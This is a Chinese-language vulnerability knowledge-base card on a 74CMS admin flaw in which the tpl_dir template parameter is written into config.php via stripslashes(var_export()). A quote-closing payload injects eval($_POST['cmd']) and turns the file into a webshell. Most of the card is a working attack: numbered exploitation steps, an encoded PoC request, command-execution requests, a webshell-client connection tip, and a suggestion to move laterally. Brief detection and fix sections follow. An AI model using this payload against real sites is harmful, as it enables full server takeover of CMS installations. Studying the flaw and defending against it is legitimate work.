---
id: web-php-framework-74cms-tpl-dir-config-php-injection
title: 74CMS 后台风格模板 tpl_dir 经 stripslashes(var_export) 写入 config.php：闭合数组字符串注入 eval，访问配置即 getshell
type: scenario
domain: web
path: web/php/framework
technique: 74cms-tpl-dir-config-file-code-injection
tags:
- php
- cms
- 74cms
- config-injection
- code-injection
- backend
- webshell
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-12'
updated: '2026-12-18'
verification:
  verified_by: V1379
  verified_at: '2026-12-18T20:44:54+08:00'
  notes: 复核并修正：对照同漏洞分析原文与源码截图，update_config 实际写入为 stripslashes(var_export($config, true))（var_export 把单引号转义为反斜杠转义后 stripslashes 又删掉反斜杠，转义被撤销的双重转义缺陷），TplController::set 取 tpl_dir 后调用 update_config(array('DEFAULT_THEME'=>$tpl_dir))；据此修正标题/结论/原理/触发条件/变体描述（原卡写成单引号直接拼接、无需处理反斜杠，与源码不符），并按原文标题设置 affected_versions（v4.2.1-v4.2.129）；原实测环境 v4.2.111 仅作环境线索。本次未复跑 PoC。
affected_versions: 74CMS v4.2.1-v4.2.129（原文标题）
url: /docs/web/php/framework/web-php-framework-74cms-tpl-dir-config-php-injection/
draft: false
kb_aliases:
- 74cms 后台模板设置注入
- tpl_dir 注入
- Application/Home/Conf/config.php getshell
- 模板目录参数代码注入
- 74cms 后台 getshell
- 配置数组字符串闭合
---

## 一句话结论

74CMS 后台「工具 → 风格模板 → 可用模板」切换模板时，`TplController::set` 把 `tpl_dir` 以 `DEFAULT_THEME` 键合并进配置，再经 `BackendController::update_config()` 以 `stripslashes(var_export($config, true))` 写入 `Application/Home/Conf/config.php`：`var_export` 把单引号转义成 `\'`，`stripslashes` 又删掉反斜杠还原成裸单引号，转义被撤销。提交 `','a',eval($_POST['cmd']),'` 即可闭合数组元素字符串、把 `eval($_POST['cmd'])` 作为数组元素注入，访问 `http://target/Application/Home/Conf/config.php` 时数组字面量被求值，任意 PHP 代码执行，可直接作为一句话木马连接（密码 `cmd`）。

## 原理

- **写入点**：后台模板切换动作 `index.php?m=admin&c=tpl&a=set&tpl_dir=default`（`Application/Admin/Controller/TplController.class.php::set`）取 `$tpl_dir = I('request.tpl_dir','','trim')`，随后 `$this->update_config(array('DEFAULT_THEME'=>$tpl_dir))`；`BackendController::update_config()` 以 `file_put_contents($config_file, "<?php \nreturn " . stripslashes(var_export($config, true)) . ";", LOCK_EX)` 重写 `Application/Home/Conf/config.php`（`return array(...)` 形式的 PHP 配置，被 `Application` 入口普遍 include）。
- **为什么可注入（双重转义缺陷）**：`var_export` 输出 PHP 数组字面量时会把字符串值里的单引号转义为 `\'`，但 `update_config` 随后对它调用 `stripslashes` 删掉反斜杠，转义被撤销，单引号重新变回裸引号。输入 `','a',eval($_POST['cmd']),'` 后整句变成 `'DEFAULT_THEME' => '','a',eval($_POST['cmd']),'',`——前两个字符 `',` 闭合原字符串并结束数组元素，`'a'` 成为下一个元素，`eval(...)` 成为合法的数组元素表达式，最后的 `'` 与模板自带的收尾引号配对，语法保持完整（`phpinfo()` 载荷实测生成 `'DEFAULT_THEME' => '', 'a',phpinfo(),'',`，数组尾部多出 `0 => 'a', 1 => true, 2 => ''`）。
- **为什么访问配置文件就执行**：PHP include 该配置时会构造返回数组，构造过程中数组元素表达式 `eval($_POST['cmd'])` 被真实求值；eval 内部再解析执行 `cmd` 的 POST 内容，因此 `POST cmd=phpinfo();`、`POST cmd=system('whoami');` 都直接执行。配置数组多出几个元素不影响“include 即执行”的效果。
- **利用面**：`config.php` 位于 Web 根下的固定路径，可直接 HTTP 访问，也可被任意业务页面 include；因此同一份注入既能在入口页面触发，也能作为独立一句话木马被蚁剑等客户端连接（实测连接密码为 `cmd`）。
- **环境线索**：实测环境后台页脚为 74cms v4.2.111（仅测试环境版本）；同漏洞分析原文标题给出的受影响区间为 v4.2.1-v4.2.129（本卡 `affected_versions` 据此设置）。

## 触发条件

- 已取得 74CMS 后台管理员会话（弱口令、注入拖库、越权等均可作为前置入口）。
- 后台存在「风格模板/模板切换」功能，且切换动作把模板目录名写入 PHP 配置文件。
- Web 进程对 `Application/Home/Conf/config.php` 可写；配置写入使用 `var_export` 后又调用 `stripslashes` 撤销其转义（或等效的无转义字符串拼接）。
- 目标未对 `tpl_dir` 做模板名白名单（仅 `trim` 等常规过滤不足以阻止引号/括号）。

## 利用步骤

1. 登录后台，进入「工具 → 风格模板 → 可用模板」，选择任一模板并抓取切换请求：
   `GET /index.php?m=admin&c=tpl&a=set&tpl_dir=default HTTP/1.1`
2. 把 `tpl_dir` 改为闭合注入载荷（原样 URL 编码后提交）：
   ```
   tpl_dir=','a',eval($_POST['cmd']),'
   ```
   保存成功后配置文件中出现 `'DEFAULT_THEME' => '','a',eval($_POST['cmd']),'',` 形态的代码（`stripslashes(var_export())` 写出的原文载荷）。
3. 访问配置文件触发：
   ```
   POST /Application/Home/Conf/config.php HTTP/1.1
   Content-Type: application/x-www-form-urlencoded

   cmd=phpinfo();
   ```
   或 `GET` 携带同名参数、用蚁剑以 `http://target/Application/Home/Conf/config.php`、密码 `cmd` 连接。
4. 执行系统命令验证（如 `cmd=system('whoami');`），随后可按需写入独立 WebShell 或继续横向。

## PoC

```http
GET /index.php?m=admin&c=tpl&a=set&tpl_dir=%27%2C%27a%27%2Ceval%28%24_POST%5B%27cmd%27%5D%29%2C%27 HTTP/1.1
Host: target
Cookie: PHPSESSID=<管理员会话>
```

```http
POST /Application/Home/Conf/config.php HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

cmd=system('whoami');
```

```php
// 写入后的配置文件片段（示意）
return array(
    // ...
    'DEFAULT_THEME' => '','a',eval($_POST['cmd']),'',
    // ...
);
```

## 变体与关联

- **同产品另一种配置注入**：74CMS 后台 `site_domain` 走 `stripslashes(var_export($config, true))` 写入 `Application/Common/Conf/url.php`；本卡 `tpl_dir` 同样经 `update_config` 的 `stripslashes(var_export($config, true))` 写 `Application/Home/Conf/config.php`，属同一“双重转义”模式，只是入口（后台模板切换 vs 网站域名设置）与落点文件不同，可并存判断。
- **同类模式**：任何“后台设置值写入 `return array`/`define()` 形式的 PHP 配置文件”的 CMS 都可套用“闭合字符串 + 注入表达式”的思路；若写入用 `var_export` 且没有 `stripslashes`，则裸单引号会被转义，需要另找转义缺陷；若写入直接单引号拼接且无转义，则不需要 `stripslashes` 这一环。
- **触发替代**：若目标禁止直接访问 `config.php`，可改为访问任意会 include 该配置的入口（首页、后台页面等），注入的 eval 同样执行。
- **边界**：模板名做了白名单、写入前 `addslashes`/`var_export`、配置文件改为非 PHP 格式（JSON/ini）或目录不可写时，链断。

## 检测与防御

- **检测**：`Application/Home/Conf/config.php` 等配置文件中出现 `eval(`、`$_POST`/`$_REQUEST`、异常数组元素或裸单引号；后台切换模板请求的 `tpl_dir` 含引号、括号、逗号等非模板名字符。
- **修复**：`tpl_dir` 按已知模板目录白名单校验（如仅 `default` 与已安装模板名），禁止把用户输入作为 PHP 代码拼接；若配置写入使用 `var_export`，不得在其后调用 `stripslashes`。
- **加固**：配置文件目录对 Web 进程只读（安装/改模板时临时放开）、配置读写改用非可执行格式、WAF 对 `tpl_dir` 中的引号/`eval` 关键字告警。
